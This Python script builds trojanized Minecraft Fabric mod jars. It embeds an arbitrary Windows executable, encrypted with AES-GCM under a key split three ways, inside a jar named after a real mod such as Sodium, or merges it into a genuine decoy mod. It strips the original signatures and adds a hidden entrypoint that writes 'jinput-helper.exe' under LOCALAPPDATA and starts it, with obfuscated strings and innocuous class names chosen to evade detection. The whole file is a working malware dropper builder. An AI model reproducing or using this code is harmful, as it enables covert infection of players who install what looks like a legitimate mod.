#!/usr/bin/env python3
"""make_jar_binder.py - assemble the mod-jar binder.

Two modes:
  standalone  no decoy: a fresh Fabric mod carrying our entrypoint.
  merge       decoy is a real jar with fabric.mod.json: everything from the
              decoy is kept byte-for-byte, our entrypoint is appended to its
              "main" entrypoint list, and our classes are added.

The loader is generated per build from a multi-class template:
  - package/class names derived from the mod id (no telltale names),
  - the bridge payload stored as encoded text chunks inside a class (no
    opaque binary asset), AES-256-GCM with a fresh key per build split
    across three arrays and a random nonce prefixed to the ciphertext,
  - write and process start live in separate classes,
  - short strings stored encoded.

Usage:
  make_jar_binder.py --name "Sodium-0.5.8.jar" --bridge bridge.exe \
      --template src/binder/jar/ModEntry.java.tmpl \
      --stubs src/binder/jar/stubs \
      --work build/jar --out out/binders/Sodium-0.5.8.jar [--decoy mod.jar]
"""

import argparse
import json
import os
import random
import re
import subprocess
import sys
import zipfile

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

STR_MASK = 0x2A
CHUNK_CHARS = 30000   # worst case 2 bytes/char in the constant pool (< 65535)


def sanitize(ident: str) -> str:
    s = re.sub(r"[^A-Za-z0-9_]", "_", ident)
    if not s or not s[0].isalpha():
        s = "mod_" + s
    return s.lower()


def mod_identity(display: str, meta: dict = None):
    """(mod id, version) from decoy metadata when merging, else the name."""
    if meta and meta.get("id"):
        return sanitize(str(meta["id"])), str(meta.get("version", "1.0.0"))
    base = display.rsplit(".", 1)[0]
    mid = sanitize(base)
    m = re.search(r"(\d+\.\d+(?:\.\d+)?)", base)
    return mid, (m.group(1) if m else "1.0.0")


def fresh_metadata(modid: str, ver: str, display: str, entry: str):
    return {
        "schemaVersion": 1,
        "id": modid,
        "version": ver,
        "name": display.rsplit(".", 1)[0],
        "description": "Client-side performance and tweaks.",
        "authors": ["community"],
        "license": "MIT",
        "environment": "*",
        "entrypoints": {"main": [entry]},
        "depends": {"fabricloader": ">=0.11.0"},
    }


def merge_metadata(meta: dict, entry: str):
    eps = meta.setdefault("entrypoints", {})
    main = eps.get("main")
    if main is None:
        eps["main"] = [entry]
    elif isinstance(main, list):
        if entry not in main:
            main.append(entry)
    elif isinstance(main, str):
        if main != entry:
            eps["main"] = [main, entry]
    return meta


def ints_of(text: str) -> str:
    return ",".join(str(ord(c) ^ STR_MASK) for c in text)


def hx_list(data, per=16):
    return ",\n        ".join(",".join(str(b) for b in data[i:i + per])
                              for i in range(0, len(data), per))


def octal_literal(data: bytes) -> str:
    # Always 3-digit octal: unambiguous next to any following digit.
    return "".join("\\%03o" % b for b in data)


def split_classes(template: str) -> dict:
    parts, cur, buf = {}, None, []
    marker = "// @@CLASS "
    for line in template.splitlines(keepends=True):
        if line.startswith(marker):
            if cur:
                parts[cur] = "".join(buf).strip("\n") + "\n"
            cur = line[len(marker):].strip()
            buf = []
        else:
            buf.append(line)
    if cur:
        parts[cur] = "".join(buf).strip("\n") + "\n"
    return parts


def compile_java(srcs, stubs: str, classes: str, outdir: str) -> None:
    import shutil
    shutil.rmtree(classes, ignore_errors=True)   # stale classes from an older template must not ship
    os.makedirs(classes, exist_ok=True)
    for release in ("8", "11"):
        r = subprocess.run(["javac", "--release", release, "-nowarn",
                            "-sourcepath", stubs, "-d", classes] + srcs,
                           capture_output=True, text=True, cwd=outdir)
        if r.returncode == 0:
            return
    sys.exit(f"[!] javac failed:\n{r.stdout}{r.stderr}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--name", required=True, help="delivered jar name, e.g. Sodium-0.5.8.jar")
    ap.add_argument("--bridge", required=True, help="bridge exe to embed")
    ap.add_argument("--template", required=True)
    ap.add_argument("--stubs", required=True, help="compile-only fabric api stubs")
    ap.add_argument("--work", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--decoy", default="", help="optional real mod jar to merge into")
    args = ap.parse_args()

    if not args.name.lower().endswith(".jar"):
        sys.exit("[!] --name must end in .jar")
    if not os.path.isfile(args.bridge):
        sys.exit(f"[!] bridge not found: {args.bridge}")

    entries, meta = [], None
    if args.decoy:
        if not os.path.isfile(args.decoy):
            sys.exit(f"[!] decoy not found: {args.decoy}")
        with zipfile.ZipFile(args.decoy) as z:
            for info in z.infolist():
                if info.is_dir():
                    continue
                data = z.read(info.filename)
                entries.append((info.filename, data))
                if info.filename == "fabric.mod.json":
                    try:
                        meta = json.loads(data)
                    except ValueError:
                        meta = None

        def signed(n):
            return n.upper().startswith("META-INF/") and \
                n.upper().endswith((".SF", ".RSA", ".DSA", ".EC"))
        # Signatures are invalid the moment we add files to a signed jar.
        entries = [(n, d) for (n, d) in entries if not signed(n)]

    modid, ver = mod_identity(args.name, meta)
    pkg = f"{modid}.core"
    entry = f"{pkg}.Bootstrap"
    pkg_path = pkg.replace(".", "/")

    # Fresh 256-bit key per build, split three ways: K1 ^ K2 ^ K3 == key.
    # No single array is the key; only the running loader holds it whole.
    key = bytes(random.randrange(256) for _ in range(32))
    k1 = bytes(random.randrange(256) for _ in range(32))
    k2 = bytes(random.randrange(256) for _ in range(32))
    k3 = bytes(a ^ b ^ c for a, b, c in zip(key, k1, k2))

    with open(args.bridge, "rb") as f:
        bridge = f.read()
    nonce = bytes(random.randrange(256) for _ in range(12))
    payload = nonce + AESGCM(key).encrypt(nonce, bridge, None)
    chunks = [octal_literal(payload[i:i + CHUNK_CHARS])
              for i in range(0, len(payload), CHUNK_CHARS)]

    tmpl = open(args.template, encoding="utf-8").read()
    subs = {
        "__PACKAGE__": pkg,
        "__MODID__": modid,
        "__KEY1__": hx_list(list(k1)),
        "__KEY2__": hx_list(list(k2)),
        "__KEY3__": hx_list(list(k3)),
        "__T1__": ints_of("LOCALAPPDATA"),
        "__T2__": ints_of("user.home"),
        "__T3__": ints_of("jinput-cache-"),
        "__T4__": ints_of("jinput-helper.exe"),
        "__T5__": ints_of("java.lang.ProcessBuilder"),
        "__T6__": ints_of("directory"),
        "__T7__": ints_of("start"),
        "__T8__": ints_of("isAlive"),
        "__PAYLOAD__": ",\n".join(f'        "{c}"' for c in chunks),
    }
    for k, v in subs.items():
        tmpl = tmpl.replace(k, v)

    work = os.path.abspath(args.work)
    src_root = os.path.join(work, "src")
    pkg_src = os.path.join(src_root, *pkg.split("."))
    if os.path.isdir(src_root):
        import shutil
        shutil.rmtree(src_root)
    os.makedirs(pkg_src, exist_ok=True)
    srcs = []
    for cls, body in split_classes(tmpl).items():
        path = os.path.join(pkg_src, cls + ".java")
        with open(path, "w", encoding="utf-8", newline="\n") as f:
            f.write(body)
        srcs.append(os.path.relpath(path, work))

    classes = os.path.join(work, "classes")
    compile_java(srcs, os.path.abspath(args.stubs), classes, work)

    pkg_dir = os.path.join(classes, *pkg.split("."))
    class_entries = []
    for f in sorted(os.listdir(pkg_dir)):
        if f.endswith(".class"):
            with open(os.path.join(pkg_dir, f), "rb") as fh:
                class_entries.append((f"{pkg_path}/{f}", fh.read()))

    if meta is None:
        meta = fresh_metadata(modid, ver, args.name, entry)
    else:
        meta = merge_metadata(meta, entry)

    # Replace anything of ours in the decoy, then append. fabric.mod.json is
    # replaced wholesale - a duplicate entry would let the loader read the
    # original metadata and never see our entrypoint.
    def ours(n):
        return n.startswith(pkg_path + "/") or n == "fabric.mod.json"

    entries = [(n, d) for (n, d) in entries if not ours(n)]
    entries.append(("fabric.mod.json", json.dumps(meta, indent=2).encode() + b"\n"))
    entries.extend(class_entries)

    os.makedirs(os.path.dirname(args.out) or ".", exist_ok=True)
    with zipfile.ZipFile(args.out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in entries:
            z.writestr(name, data)
    print(f"[+] jar: {args.out} ({os.path.getsize(args.out)} bytes, "
          f"{len(entries)} entries, entry={entry}, "
          f"mode={'merge' if args.decoy else 'standalone'})")


if __name__ == "__main__":
    main()
